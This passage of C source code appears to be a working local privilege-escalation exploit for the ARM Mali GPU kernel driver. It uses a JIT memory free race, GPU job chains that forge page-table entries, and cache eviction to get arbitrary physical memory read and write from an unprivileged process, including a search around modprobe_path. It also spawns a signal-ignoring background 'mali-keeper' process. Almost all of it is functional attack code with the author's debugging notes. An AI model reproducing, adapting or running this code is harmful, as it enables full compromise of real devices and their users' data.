    uint64_t t_end = (uint64_t)wall_sec() + timeout_ms / 1000 + 2;
    for (;;) {
        if ((uint64_t)wall_sec() > t_end) return -1;
        if (poll(&pfd, 1, 200) <= 0 || !(pfd.revents & POLLIN)) continue;
        struct jd_event e;
        if (read(mali_fd, &e, sizeof(e)) != (ssize_t)sizeof(e)) return -1;
        if (e.atom_number == nr) { *code = e.event_code; return 0; }
        /* keep other atoms' events for their own waiters */
        int found = 0;
        for (int i = 0; i < nevring; i++)
            if (evring[i].nr == e.atom_number) { evring[i].code = e.event_code; found = 1; break; }
        if (!found && nevring < 64) {
            evring[nevring].nr = e.atom_number;
            evring[nevring].code = e.event_code;
            nevring++;
        }
    }
}

static int pop_event_for(uint8_t nr, uint32_t *code)
{
    for (int i = 0; i < nevring; i++)
        if (evring[i].nr == nr) {
            *code = evring[i].code;
            for (; i < nevring - 1; i++) evring[i] = evring[i + 1];
            nevring--;
            return 0;
        }
    return -1;
}

static int wait_atom(uint8_t nr, uint32_t *code, int timeout_ms)
{
    if (pop_event_for(nr, code) == 0) return 0;
    return wait_event_for(nr, code, timeout_ms);
}

static void job_sync(uint8_t type)
{
    struct kbase_ioctl_mem_sync ms;
    memset(&ms, 0, sizeof(ms));
    ms.handle = (uintptr_t)jobbuf; ms.user_addr = (uintptr_t)jobbuf;
    ms.size = 0x1000; ms.type = type;
    ioctl(mali_fd, IOC_MEM_SYNC, &ms);
}

static uint32_t probe_write(uint64_t page, uint64_t value, int timeout_ms)
{
    struct wv_job *j = (struct wv_job *)jobbuf;
    memset(j, 0, sizeof(*j));
    j->w0 = 1u | (2u << 1) | (1u << 16);
    j->address = region_va + page * 0x1000;
    j->wtype = 7;
    j->value = value;
    job_sync(1);
    struct base_jd_atom_v2 a;
    memset(&a, 0, sizeof(a));
    a.jc = (uintptr_t)jobbuf;
    a.atom_number = atom_ctr++;
    a.device_nr = 0;
    a.core_req = REQ_CS | REQ_SPECIFIC_GROUP;
    if (submit_atom(&a) < 0) return 0xdeadbeef;
    uint32_t code = 0;
    wait_event_for(a.atom_number, &code, timeout_ms);
    return code;
}

static int jit_alloc_commit(uint64_t commit, uint32_t *code)
{
    struct base_jit_alloc_info ai;
    memset(&ai, 0, sizeof(ai));
    ai.gpu_alloc_addr = (uintptr_t)scratch;
    ai.va_pages = VA_PAGES;
    ai.commit_pages = commit;
    ai.extent = 1;
    ai.id = 1;
    struct base_jd_atom_v2 a;
    memset(&a, 0, sizeof(a));
    a.jc = (uintptr_t)&ai;
    a.nr_extres = 1;
    a.atom_number = atom_ctr++;
    a.core_req = REQ_JIT_ALLOC;
    if (submit_atom(&a) < 0) return -1;
    return wait_event_for(a.atom_number, code, 15000);
}

static int jit_free_atom(uint32_t *code)
{
    uint8_t fid = 1;
    struct base_jd_atom_v2 a;
    memset(&a, 0, sizeof(a));
    a.jc = (uintptr_t)&fid;
    a.nr_extres = 1;
    a.atom_number = atom_ctr++;
    a.core_req = REQ_JIT_FREE;
    if (submit_atom(&a) < 0) return -1;
    return wait_event_for(a.atom_number, code, 15000);
}

/* Submit JIT_FREE without waiting for its event.  The soft-job finish (and
 * hence the page free) happens synchronously inside the submit ioctl, so
 * the caller can wake the child before paying the event-wait latency. */
static uint8_t jit_free_submit(void)
{
    uint8_t fid = 1;
    struct base_jd_atom_v2 a;
    memset(&a, 0, sizeof(a));
    a.jc = (uintptr_t)&fid;
    a.nr_extres = 1;
    a.atom_number = atom_ctr++;
    a.core_req = REQ_JIT_FREE;
    if (submit_atom(&a) < 0) return 0;
    return a.atom_number;
}

static int setup_ctx(void)
{
    struct kbase_ioctl_version_check vc = {0, 0};
    if (ioctl(mali_fd, IOC_VERSION_CHECK, &vc) < 0) return -1;
    struct kbase_ioctl_set_flags sf = {0};
    if (ioctl(mali_fd, IOC_SET_FLAGS, &sf) < 0) return -1;
    map_track = mmap(NULL, 0x1000, PROT_NONE, MAP_SHARED, mali_fd,
                     (off_t)BASE_MEM_MAP_TRACKING_HANDLE);
    if (map_track == MAP_FAILED) return -1;
    struct kbase_ioctl_mem_jit_init ji;
    memset(&ji, 0, sizeof(ji));
    ji.va_pages = VA_PAGES;
    ji.max_allocations = 255;
    ji.trim_level = 100;
    if (ioctl(mali_fd, IOC_JIT_INIT_V2, &ji) < 0) return -1;
    union kbase_ioctl_mem_alloc sa = { .in = { 1, 1, 0,
        P_CPU_RD | P_CPU_WR | P_GPU_RD | P_GPU_WR | P_SAME_VA } };
    if (ioctl(mali_fd, IOC_MEM_ALLOC, &sa) < 0) return -1;
    scratch = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                   MAP_SHARED, mali_fd, (off_t)sa.out.gpu_va);
    if (scratch == MAP_FAILED) return -1;
    union kbase_ioctl_mem_alloc ja = { .in = { 1, 1, 0,
        P_CPU_RD | P_CPU_WR | P_GPU_RD | P_GPU_WR | P_SAME_VA } };
    if (ioctl(mali_fd, IOC_MEM_ALLOC, &ja) < 0) return -1;
    jobbuf = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                  MAP_SHARED, mali_fd, (off_t)ja.out.gpu_va);
    if (jobbuf == MAP_FAILED) return -1;
    union kbase_ioctl_mem_alloc da = { .in = { 512, 512, 0,
        P_CPU_RD | P_CPU_WR | P_GPU_RD | P_GPU_WR | P_SAME_VA } };
    if (ioctl(mali_fd, IOC_MEM_ALLOC, &da) < 0) return -1;
    desc_gpu = da.out.gpu_va;
    desc_cpu = mmap(NULL, 512 * 0x1000, PROT_READ | PROT_WRITE,
                    MAP_SHARED, mali_fd, (off_t)desc_gpu);
    if (desc_cpu == MAP_FAILED) return -1;
    printf("[*] desc region gpu %llx cpu %p anchor %s\n",
           (unsigned long long)desc_gpu, desc_cpu,
           (uint64_t)(uintptr_t)desc_cpu == desc_gpu ? "ok" : "NO");
    return 0;
}

static int prefill_pools(void)
{
    union kbase_ioctl_mem_alloc pf = { .in = { PREFILL, PREFILL, 0,
        P_CPU_RD | P_CPU_WR | P_GPU_RD | P_GPU_WR | P_SAME_VA } };
    if (ioctl(mali_fd, IOC_MEM_ALLOC, &pf) < 0) return -1;
    uint64_t va = pf.out.gpu_va;
    return ioctl(mali_fd, IOC_MEM_FREE, &va);
}

static uint64_t drain_va;

/* Allocate a normal GPU region and keep it alive to drain the kctx/device
 * memory pools, forcing the F2 page-fault grow to go to buddy (slow). */
static int drain_pools(void)
{
    union kbase_ioctl_mem_alloc dr = { .in = { DRAIN, DRAIN, 0,
        P_GPU_RD | P_GPU_WR } };
    if (ioctl(mali_fd, IOC_MEM_ALLOC, &dr) < 0) {
        union kbase_ioctl_mem_alloc d2 = { .in = { DRAIN, DRAIN, 0,
            P_CPU_RD | P_CPU_WR | P_GPU_RD | P_GPU_WR | P_SAME_VA } };
        if (ioctl(mali_fd, IOC_MEM_ALLOC, &d2) < 0)
            return -1;
        drain_va = d2.out.gpu_va;
    } else {
        drain_va = dr.out.gpu_va;
    }
    printf("[*] drain held %llu pages gpu %llx\n",
           (unsigned long long)DRAIN, (unsigned long long)drain_va);
    return 0;
}

/*
 * Migratetype priming (final33).
 *
 * The F2 fault grow allocates its 4096 pages with GFP_HIGHUSER (UNMOVABLE).
 * /proc/pagetypeinfo on the Play3 shows the UNMOVABLE free lists are empty
 * at steady state, so the grow falls back to MOVABLE pageblocks.  The trim
 * then frees those pages onto the MOVABLE lists, the child's UNMOVABLE PTE
 * pages never see them, and every page1 stays 0x42 (no forged chunk).
 *
 * The fault-time grow (page_fault_worker -> page_fault_try_alloc) consumes
 * the kctx+device pools FIRST, before growing from buddy.  So the device
 * pool's UNMOVABLE-block pages must be captured BEFORE the F1 grow: a normal
 * MEM_ALLOC before probe_write(F1) pulls them into a region H we hold.
 * After the F1 grow we:
 *   1. allocate B (pools empty -> buddy pages), free B -> fills both pools;
 *   2. free H -> pools full, so all its pages (incl. the device pool's
 *      UNMOVABLE ones) spill to buddy;
 *   3. allocate C (20000 pages) -> empties both pools again.
 * The UNMOVABLE buddy list is now populated, so the F2 grow's pages come
 * from UNMOVABLE pageblocks and the child's PTE pages can reclaim them.
 * C replaces the drain region as the GPU L2 eviction target.
 */
static uint64_t hold_h_va;
static size_t hold_h_pages;

static int capture_pool_pages(void)
{
    union kbase_ioctl_mem_alloc h = { .in = { DRAIN, DRAIN, 0,
        P_GPU_RD | P_GPU_WR } };
    if (ioctl(mali_fd, IOC_MEM_ALLOC, &h) < 0) {
        printf("[-] capture: H alloc failed: %s\n", strerror(errno));
        return -1;
    }
    hold_h_va = h.out.gpu_va;
    hold_h_pages = DRAIN;
    printf("[*] capture: H held %llu pages gpu %llx\n",
           (unsigned long long)hold_h_pages, (unsigned long long)hold_h_va);
    return 0;
}

static int prime_unmovable(void)
{
    uint64_t va;
    union kbase_ioctl_mem_alloc b = { .in = { DRAIN, DRAIN, 0,
        P_GPU_RD | P_GPU_WR } };
    if (ioctl(mali_fd, IOC_MEM_ALLOC, &b) < 0) {
        printf("[-] prime: B alloc failed: %s\n", strerror(errno));
        return -1;
    }
    va = b.out.gpu_va;
    if (ioctl(mali_fd, IOC_MEM_FREE, &va) < 0) {
        printf("[-] prime: B free failed: %s\n", strerror(errno));
        return -1;
    }
    va = hold_h_va;
    hold_h_va = 0;
    if (ioctl(mali_fd, IOC_MEM_FREE, &va) < 0) {
        printf("[-] prime: H free failed: %s\n", strerror(errno));
        return -1;
    }
    {
        union kbase_ioctl_mem_alloc c = { .in = { DRAIN, DRAIN, 0,
            P_GPU_RD | P_GPU_WR } };
        if (ioctl(mali_fd, IOC_MEM_ALLOC, &c) < 0) {
            printf("[-] prime: C alloc failed: %s\n", strerror(errno));
            return -1;
        }
        drain_va = c.out.gpu_va;
    }
    printf("[*] prime: B fill+free, H freed, C held gpu %llx\n",
           (unsigned long long)drain_va);
    return 0;
}

static void dump_ptype(const char *tag)
{
    FILE *f = fopen("/proc/pagetypeinfo", "r");
    if (!f) { printf("[*] ptype %s: unreadable\n", tag); return; }
    char line[512];
    while (fgets(line, sizeof line, f)) {
        if (strstr(line, "type    Unmovable") ||
            strstr(line, "type      Movable") ||
            strstr(line, "type  Reclaimable"))
            printf("[*] ptype %s: %s", tag, line);
    }
    fclose(f);
}

/* ---------------- job-chain writer ---------------- */
struct pair { uint64_t addr, val; };

static uint32_t chain_run(struct pair *js, int n, int timeout_ms)
{
    struct kbase_ioctl_mem_sync ms;
    for (int b = 0; b < n; b += 16384) {
        int cnt = n - b < 16384 ? n - b : 16384;
        memset(desc_cpu, 0, (size_t)cnt * 64);
        for (int k = 0; k < cnt; k++) {
            struct wv_job *j = (struct wv_job *)(desc_cpu + (size_t)k * 64);
            j->w0 = 1u | (2u << 1) | (1u << 16);
            /* compat SAME_VA: the GPU VA IS the CPU mmap address */
            j->next = (k + 1 < cnt)
                ? ((uint64_t)(uintptr_t)desc_cpu + (uint64_t)(k + 1) * 64) : 0;
            j->address = js[b + k].addr;
            j->wtype = 7;
            j->value = js[b + k].val;
        }
        memset(&ms, 0, sizeof(ms));
        ms.handle = (uintptr_t)desc_cpu; ms.user_addr = (uintptr_t)desc_cpu;
        ms.size = (uint64_t)cnt * 64; ms.type = 1;
        if (ioctl(mali_fd, IOC_MEM_SYNC, &ms) < 0)
            printf("[!] desc sync failed: %s\n", strerror(errno));

        struct base_jd_atom_v2 a;
        memset(&a, 0, sizeof(a));
        a.jc = (uint64_t)(uintptr_t)desc_cpu;
        a.atom_number = atom_ctr++;
        a.device_nr = 0;
        a.core_req = REQ_CS | REQ_SPECIFIC_GROUP;
        if (submit_atom(&a) < 0) return 0xdeadbeef;
        uint32_t code = 0;
        if (wait_event_for(a.atom_number, &code, timeout_ms) != 0) return 0xdead2;
        if (code != 0x1) return code;
    }
    return 0x1;
}

/* Force the parent kctx to be scheduled out and the GPU to go idle by
 * opening a second kbase context in this same process and running one
 * successful job on it.  A fork/exec helper is not used because the parent
 * has 36,989 cmap VMAs by this point. */
static int pulse_second_kctx(void)
{
    int s_fd = mali_fd;
    uint64_t s_region = region_va;
    uint64_t *s_scratch = scratch;
    uint8_t *s_jobbuf = jobbuf;
    uint8_t *s_desc_cpu = desc_cpu;
    uint64_t s_desc_gpu = desc_gpu;
    void *s_map_track = map_track;
    uint8_t s_atom = atom_ctr;
    int s_nev = nevring;
    struct { uint8_t nr; uint32_t code; } s_evring[64];
    int rc = 0;

    memcpy(s_evring, evring, sizeof evring);

    mali_fd = open("/dev/mali0", O_RDWR | O_CLOEXEC);
    if (mali_fd < 0) {
        fprintf(stderr, "[pulse] open failed: %s\n", strerror(errno));
        rc = -1;
        goto restore;
    }
    scratch = NULL; jobbuf = NULL; desc_cpu = NULL; desc_gpu = 0;
    map_track = NULL; atom_ctr = 10; nevring = 0;
    if (setup_ctx() < 0) {
        fprintf(stderr, "[pulse] setup failed: %s\n", strerror(errno));
        rc = -1;
        goto cleanup;
    }
    {
        /* desc_gpu is the mmap cookie; the real GPU VA is desc_cpu
         * (SAME_VA).  Writing to desc_gpu+0x1000 terminated the job. */
        struct pair js[1] = {
            { (uint64_t)(uintptr_t)desc_cpu + 0x1000, 0x1234 }
        };
        uint32_t code = chain_run(js, 1, 10000);
        fprintf(stderr, "[pulse] job code=0x%x wrote=0x%x\n", code,
                *(volatile uint32_t *)(desc_cpu + 0x1000));
        rc = (code == 0x1) ? 0 : -1;
    }
cleanup:
    if (desc_cpu) munmap(desc_cpu, 512 * 0x1000);
    if (jobbuf) munmap(jobbuf, 0x1000);
    if (scratch) munmap(scratch, 0x1000);
    if (map_track) munmap(map_track, 0x1000);
    if (mali_fd >= 0) close(mali_fd);
restore:
    mali_fd = s_fd;
    region_va = s_region;
    scratch = s_scratch;
    jobbuf = s_jobbuf;
    desc_cpu = s_desc_cpu;
    desc_gpu = s_desc_gpu;
    map_track = s_map_track;
    atom_ctr = s_atom;
    nevring = s_nev;
    memcpy(evring, s_evring, sizeof evring);
    return rc;
}

/* Evict the GPU L2 after writing the stale PTEs: write distinct cache lines
 * (4 lines per page of the 20000-page drain region = 80K lines / 5MB) through
 * the GPU.  The GPU L2 is not coherent with the CPU, so PTE writes that stay
 * in the GPU L2 are invisible to the child's page-table walk. */
static uint32_t gpu_l2_evict(void)
{
    static struct pair js[4 * 20000];
    int n = 0;
    for (int i = 0; i < 20000; i++)
        for (int o = 0; o < 4; o++) {
            js[n].addr = drain_va + (uint64_t)i * 0x1000 + (uint64_t)o * 64;
            js[n].val = 0x5555555555555555ull;
            n++;
        }
    return chain_run(js, n, 30000);
}

/* Small GPU L2 eviction used after each scan candidate write: the 256 PTE
 * lines are written first, then 4096 distinct drain-region lines push them
 * out of the GPU L2 (capacity-based eviction), so the child's CPU sees the
 * new PTE in memory. */
static uint32_t gpu_l2_evict_small(void)
{
    static struct pair js[4096];
    for (int i = 0; i < 4096; i++) {
        js[i].addr = drain_va + (uint64_t)i * 0x1000;
        js[i].val = 0x6666666666666666ull;
    }
    return chain_run(js, 4096, 10000);
}

/* ---------------- child plumbing ---------------- */
static void spawn_child(void)
{
    int in[2], out[2];
    if (pipe(in) || pipe(out)) { PE("[-] pipe"); exit(1); }
    cpid = fork();
    if (cpid == 0) {
        dup2(in[0], 0); dup2(out[1], 1);
        close(in[0]); close(in[1]); close(out[0]); close(out[1]);
        for (int fd = 3; fd < 64; fd++) close(fd);
        if (getenv("ONYX_CHILD")) {
            execl(getenv("ONYX_CHILD"), "pte_child", (char *)0);
        } else {
            execl("/proc/self/exe", "ionx-child", "--internal-child", (char *)0);
        }
        _exit(127);
    }
    close(in[0]); close(out[1]);
    cin = fdopen(in[1], "w");
    cout = fdopen(out[0], "r");
    setbuf(cin, NULL);
    /* IMPORTANT: unbuffered read side.  With a stdio-read buffer, poll()
     * on the raw fd misses lines already sitting in the FILE buffer, so
     * the P loop timed out at 635 lines while the child had finished all
     * 767 and was waiting for the next command. */
    setbuf(cout, NULL);
}

static char *crecv_to(char *buf, size_t n, int ms)
{
    struct pollfd pfd = { .fd = fileno(cout), .events = POLLIN };
    if (poll(&pfd, 1, ms) <= 0) return NULL;
    return fgets(buf, (int)n, cout);
}

static char *crecv(char *buf, size_t n)
{
    return crecv_to(buf, n, 8000);
}

/* discard any pending child output up to a fresh sync marker */
static void child_drain(void)
{
    fprintf(cin, "X\n");
    char b[512];
    while (crecv(b, sizeof b))
        if (b[0] == 'O' && b[1] == 'K') break;
}

static int cresp(const char *prefix)
{
    char b[256];
    if (!crecv(b, sizeof b)) return -1;
    return strncmp(b, prefix, strlen(prefix)) == 0 ? 0 : -1;
}

/* ---------------- window ops via the live stale page ---------------- */
static uint32_t write_entry2_flat(uint64_t target);
/* Write entry1 ONLY on the verified chunk-0 PTE page (live_page).  The old
 * write_entry2_flat() overwrote entry1 of 256 stale pages on every mapping
 * change, corrupting reallocated kernel pages and causing delayed panics. */
static uint32_t write_entry1_single(uint64_t target)
{
    struct pair js[1];
    js[0].addr = region_va + (uint64_t)(STALE_LO + live_page) * 0x1000 + 8;
    js[0].val = PTE(target);
    return chain_run(js, 1, 10000);
}

/* Evict CPU0's caches from the parent side, using the pre-race 2MB
 * descriptor mapping.  The child and parent are both pinned to CPU0.  We do
 * not allocate an eviction mapping in the child after the race: any page
 * table page allocated there could itself be a stale GPU page and would be
 * corrupted by write_entry2_flat(), which is what reset the phone. */
static void cpu_thrash(void)
{
    if (!desc_cpu) return;
    volatile unsigned long *p = (volatile unsigned long *)desc_cpu;
    for (size_t o = 0; o < 512u * 0x1000u; o += 64)
        p[o / sizeof(unsigned long)] = (unsigned long)o;
    __sync_synchronize();
}

static int child_evict(void)
{
    cpu_thrash();
    return 0;
}

/* entry i (1..511) <- PTE(base + i*0x1000); entry1 covers base+0x1000 */
static uint32_t retarget(uint64_t base)
{
    static struct pair js[511];
    for (int i = 1; i <= 511; i++) {
        js[i - 1].addr = region_va + (uint64_t)(STALE_LO + live_page) * 0x1000
                         + (uint64_t)i * 8;
        js[i - 1].val = PTE(base + (uint64_t)i * 0x1000);
    }
    uint32_t rc = chain_run(js, 511, 10000);
    /* Evict CPU caches on CPU0 (same CPU as child): without this the child's
     * page-table walk can reuse cached old PTE lines (e.g. entry1 still pointing
     * at 0x3581000 left over from bsearch verify) and misread a stale mapping. */
    child_evict();
    return rc;
}

static uint64_t fast_page_valid = ~0ull;
static void fast_invalidate(void) { fast_page_valid = ~0ull; }

static int fast_map_page(uint64_t page)
{
    if (page == fast_page_valid) return 0;
    if (write_entry1_single(page) != 1) return -1;
    if (gpu_l2_evict_small() != 1) return -1;
    if (thrash_chunk0()) return -1;
    fast_page_valid = page;
    return 0;
}

/* Safe 8-byte physical read via the child's SIGBUS/SIGSEGV-protected B probe. */
static int phys_read_safe(uint64_t pa, uint64_t *out)
{
    if (fast_map_page(pa & ~0xFFFull)) return -1;
    unsigned off = 0x1000u + (unsigned)(pa & 0xfff);
    fprintf(cin, "B %u %x\n", live_chunk, off);
    char b[128];
    if (!crecv(b, sizeof b)) return -2;
    unsigned c; char st[8]; unsigned long long v = 0;
    if (sscanf(b + 2, "%u %7s %llx", &c, st, &v) != 3) return -3;
    if (strcmp(st, "ok") != 0) { *out = 0; return 1; } /* fault */
    *out = (uint64_t)v;
    return 0;
}

static int phys_write_fast(uint64_t pa, const void *buf, int len)
{
    /* Only write to physical RAM below 4GB (kernel slab/data live there). */
    if (!(pa < 0xE0000000ull || (pa >= 0x200000000ull && pa < 0x220000000ull)))
        return -10;
    const unsigned char *o = (const unsigned char *)buf;
    while (len > 0) {
        uint64_t page = pa & ~0xFFFull;
        int frac = (int)(pa & 0xFFF);
        int n = len < 0x1000 - frac ? len : 0x1000 - frac;
        if (fast_map_page(page)) return -11;
        fprintf(cin, "W %u %x ", live_chunk, 0x1000u + (unsigned)frac);
        for (int i = 0; i < n; i++) fprintf(cin, "%02x", o[i]);
        fprintf(cin, "\n");
        if (cresp("OK")) return -12;
        o += n; pa += n; len -= n;
    }
    return 0;
}

static int map_read(uint64_t pa, void *out, int len)
{
    unsigned char *o = out;
    while (len > 0) {
        uint64_t page = pa & ~0xFFFull;
        int frac = (int)(pa & 0xFFF);
        int n = len < 0x1000 - frac ? len : 0x1000 - frac;
        if (write_entry1_single(page) != 1) return -1;
        /* The GPU L2 is not coherent with the CPU: flush the freshly written
         * PTE out of the GPU L2 before the child walks its page table. */
        if (gpu_l2_evict() != 1) return -1;
        if (thrash_chunk0()) return -1;
        if (send_thrash()) return -1;
        if (child_evict() != 0) return -1;
        fprintf(cin, "R %u %x %x\n", live_chunk, 0x1000u + (unsigned)frac, (unsigned)n);
        char b[8192 + 16];
        if (!crecv(b, sizeof b) || b[0] != 'D') return -1;
        for (int i = 0; i < n; i++) {
            unsigned v; sscanf(b + 2 + i * 2, "%2x", &v);
            o[i] = (unsigned char)v;
        }
        o += n; pa += n; len -= n;
    }
    return 0;
}

static int map_write(uint64_t pa, const void *buf, int len)
{
    const unsigned char *b = buf;
    while (len > 0) {
        uint64_t page = pa & ~0xFFFull;
        int frac = (int)(pa & 0xFFF);
        int n = len < 0x1000 - frac ? len : 0x1000 - frac;
        if (write_entry1_single(page) != 1) return -1;
        if (gpu_l2_evict() != 1) return -1;
        if (thrash_chunk0()) return -1;
        if (send_thrash()) return -1;
        if (child_evict() != 0) return -1;
        fprintf(cin, "W %u %x ", live_chunk, 0x1000u + (unsigned)frac);
        for (int i = 0; i < n; i++) fprintf(cin, "%02x", b[i]);
        fprintf(cin, "\n");
        if (cresp("OK")) return -1;
        b += n; pa += n; len -= n;
    }
    return 0;
}

/* scan the CURRENT window of live_chunk: child off o <-> phys base+o-0x1000 */
static int window_scan(const unsigned char *needle, int nlen,
                       uint64_t *hits_out, int max_hits)
{
    fprintf(cin, "C %u ", live_chunk);
    for (int i = 0; i < nlen; i++) fprintf(cin, "%02x", needle[i]);
    fprintf(cin, "\n");
    int nh = 0;
    char b[256];
    while (crecv(b, sizeof b)) {
        if (b[0] == 'S') break;
        if (b[0] == 'H') {
            unsigned long off = 0;
            sscanf(b + 4, "%lx", &off);
            if (nh < max_hits) hits_out[nh] = off;
            nh++;
        }
    }
    return nh;
}

static int chunk_read(uint32_t chunk, uint32_t off, void *out, int len)
{
    fprintf(cin, "R %u %x %d\n", chunk, off, len);
    char b[8192 + 16];
    if (!crecv(b, sizeof b) || b[0] != 'D') return -1;
    for (int i = 0; i < len; i++) {
        unsigned v;
        sscanf(b + 2 + i * 2, "%2x", &v);
        ((unsigned char *)out)[i] = (unsigned char)v;
    }
    return 0;
}

static int chunk_write(uint32_t chunk, uint32_t off, const void *buf, int len)
{
    fprintf(cin, "W %u %x ", chunk, off);
    for (int i = 0; i < len; i++)
        fprintf(cin, "%02x", ((const unsigned char *)buf)[i]);
    fprintf(cin, "\n");
    return cresp("OK");
}

/* ---- helper: write PTE(target) to entry2 of top stale pages (flat) ---- */
static uint32_t write_entry2_flat(uint64_t target)
{
    static struct pair js[SCAN_N];
    int n = 0;
    for (int p = SCAN_LO; p < STALE_N; p++) {
        js[n].addr = region_va + (uint64_t)(STALE_LO + p) * 0x1000 + 8;
        js[n].val = PTE(target);
        n++;
    }
    return chain_run(js, n, 10000);
}

/* ---- helper: restore per-p page2 mapping PTE(img_phys_base+p*0x1000) ---- */
static uint32_t write_entry2_pattern(void)
{
    static struct pair js[STALE_N - WLO];
    int n = 0;
    for (int p = WLO; p < STALE_N; p++) {
        js[n].addr = region_va + (uint64_t)(STALE_LO + p) * 0x1000 + 8;
        js[n].val = PTE(img_phys_base + (uint64_t)p * 0x1000);
        n++;
    }
    return chain_run(js, n, 10000);
}

/* ---- helper: write PTE(target) to entry2 of stale pages [lo,hi) ---- */
static uint32_t write_entry2_subset(int lo, int hi, uint64_t target)
{
    static struct pair js[STALE_N - WLO];
    int n = 0;
    for (int p = lo; p < hi; p++) {
        js[n].addr = region_va + (uint64_t)(STALE_LO + p) * 0x1000 + 8;
        js[n].val = PTE(target);
        n++;
    }
    return chain_run(js, n, 10000);
}

/* Binary-search a candidate chunk's PTE page among stale pages [lo,hi).
 * Writes entry1 <- PTE(0x3581000) on [lo,mid) and checks whether the chunk's
 * page at +0x1000+0x8ac now reads "/sbi" (modprobe_path at phys 0x35818ac). */
static void log_sync(void);

static uint64_t read_chunk_qword(uint32_t chunk, uint32_t off)
{
    char rb[128];
    unsigned long long sv = 0;
    fprintf(cin, "R %u %x 8\n", chunk, off);
    if (crecv(rb, sizeof rb) && rb[0] == 'D') {
        for (int k = 0; k < 8; k++) {
            unsigned v = 0; sscanf(rb + 2 + k * 2, "%2x", &v);
            sv |= ((unsigned long long)v) << (8 * k);
        }
    }
    return sv;
}

static void flush_pt_window(void)
{
    gpu_l2_evict_small();
    thrash_chunk0();
    send_thrash();
    child_evict();
}

/* Content-free binary search for the chunk's PTE page among stale pages [lo,hi).
 * Points candidate stale pages at one of two readable low-RAM reference pages and
 * compares the chunk's page1 read; needs no knowledge of the device kernel image
 * content (works regardless of KASLR / build drift). */
static int try_bsearch_live_page(uint32_t chunk, uint32_t search_lo, uint32_t search_hi,
                                 uint32_t *out_page)
{
    static const uint64_t ref_a[] = {
        0x3581000ull, 0x100000ull, 0x800000ull, 0x1000000ull, 0x2000000ull,
    };
    uint64_t pa_a = 0, pa_b = 0;
    unsigned long long vB = 0, vA = 0;
    int got = 0;
    for (int ai = 0; ai < 5 && !got; ai++) {
        pa_a = ref_a[ai];
        for (int k = 1; k <= 8 && !got; k++) {
            pa_b = pa_a + (uint64_t)k * 0x1000ull;
            write_entry2_subset((int)search_lo, (int)search_hi, pa_b);
            flush_pt_window();
            vB = read_chunk_qword(chunk, 0x1000u);
            write_entry2_subset((int)search_lo, (int)search_hi, pa_a);
            flush_pt_window();
            vA = read_chunk_qword(chunk, 0x1000u);
            if (vA != vB) got = 1;
        }
    }
    if (!got) {
        printf("[*] bsearch chunk=%u: no distinguishable reference pair (v=%llx), skip\n",
               chunk, vA);
        log_sync();
        return 0;
    }
    write_entry2_subset((int)search_lo, (int)search_hi, pa_b);
    flush_pt_window();
    uint32_t lo = search_lo, hi = search_hi;
    int steps = 0;
    while (hi - lo > 1) {
        uint32_t mid = lo + (hi - lo) / 2;
        write_entry2_subset((int)lo, (int)hi, pa_b);     /* full reset -> no stickiness */
        write_entry2_subset((int)lo, (int)mid, pa_a);   /* candidate half -> page A */
        flush_pt_window();
        unsigned long long sv = read_chunk_qword(chunk, 0x1000u);
        int hit = (sv != vB);
        if (hit) hi = mid; else lo = mid;
        steps++;
    }
    /* Final decisive verify: reset ENTIRE range to pa_b, write ONLY page lo to pa_a. */
    write_entry2_subset((int)search_lo, (int)search_hi, pa_b);
    write_entry2_subset((int)lo, (int)lo + 1, pa_a);
    flush_pt_window();
    unsigned long long sv = read_chunk_qword(chunk, 0x1000u);
    int ok = (sv != vB);
    printf("[*] bsearch chunk=%u range=[%u,%u) steps=%d final p=%u v=%llx %s\n",
           chunk, search_lo, search_hi, steps, lo, sv, ok ? "MATCH" : "miss");
    log_sync();
    if (ok) { *out_page = lo; return 1; }
    return 0;
}

/* ---- helper: read 8 bytes at child chunk page2 (offset 0x2000) ---- */
static int read_child_page2(uint32_t chunk, uint64_t *val)
{
    char b[256];
    if (send_thrash()) return -1;
    /* 1) Evict the child's CPU caches using an unrelated mapping.  The old
     *    1.5GB S scan touched the target region itself, so its page-table
     *    walks kept re-loading the very PTE page lines we need dropped. */
    if (child_evict() != 0) return -1;
    fprintf(cin, "B %u 1000\n", chunk);
    if (!crecv(b, sizeof b)) {
        fprintf(stderr, "[!] B timeout after E\n");
        return -1;
    }
    {
        unsigned c; char st[8]; unsigned long long v = 0;
        if (b[0] == 'B' && sscanf(b + 2, "%u %7s %llx", &c, st, &v) == 3) {
            if (!strcmp(st, "ok")) { *val = v; return 0; }
            printf("[*] post-E B: %s", b);
        } else {
            printf("[*] post-E unexpected: %s", b);
        }
    }
    /* 2) Fallback: force the parent kctx out / GPU idle with a second kctx
     *    in this same process. */
    if (skip_pulse) return -1;
    if (pulse_second_kctx() < 0)
        fprintf(stderr, "[!] pulse failed\n");
    sleep(1);
    fprintf(cin, "B %u 1000\n", chunk);
    if (!crecv(b, sizeof b) || b[0] != 'B') return -1;
    {
        unsigned c; char st[8]; unsigned long long v = 0;
        if (sscanf(b + 2, "%u %7s %llx", &c, st, &v) != 3) return -1;
        if (strcmp(st, "ok") != 0) return -1;
        *val = v;
        return 0;
    }
}

/*
 * Zero every entry we ever wrote through the stale mapping. CRITICAL: the
 * child's munmap/exit zaps present PTEs with put_page — our fake entries
 * reference kernel image pages, so an unwiped state panics the kernel on
 * teardown. Must run while the stale GPU mapping (context) is still alive.
 */
static int wrote_any;
static int have_live;
static void wipe_entries(void)
{
    /* Only touch the verified chunk-0 PTE page: other stale pages may already
     * have been reallocated by the kernel, and writing zeros to them at exit
     * corrupts live kernel objects. */
    if (!have_live || !live_page) { wrote_any = 0; return; }
    static struct pair j2[512];
    for (int i = 0; i < 512; i++) {
        j2[i].addr = region_va + (uint64_t)(STALE_LO + live_page) * 0x1000
                     + (uint64_t)i * 8;
        j2[i].val = 0;
    }
    chain_run(j2, 512, 10000);
    gpu_l2_evict_small();
    have_live = 0;
    wrote_any = 0;
}

/* ---------------- main ---------------- */

/* Declarations for external compilation units / embedded blobs. */
static void keep_fd_alive(int fd) {
    if (fd < 0) return;
    pid_t p = fork();
    if (p == 0) {
        setsid();
        prctl(PR_SET_NAME, "mali-keeper", 0, 0, 0);
        signal(SIGHUP, SIG_IGN);
        signal(SIGTERM, SIG_IGN);
        signal(SIGINT, SIG_IGN);
        signal(SIGPIPE, SIG_IGN);
        for (int f = 3; f < 1024; f++) {
            if (f != fd) close(f);
        }
        for (;;) pause();
        _exit(0);
    }
}

static void log_sync(void) {
    fflush(NULL);
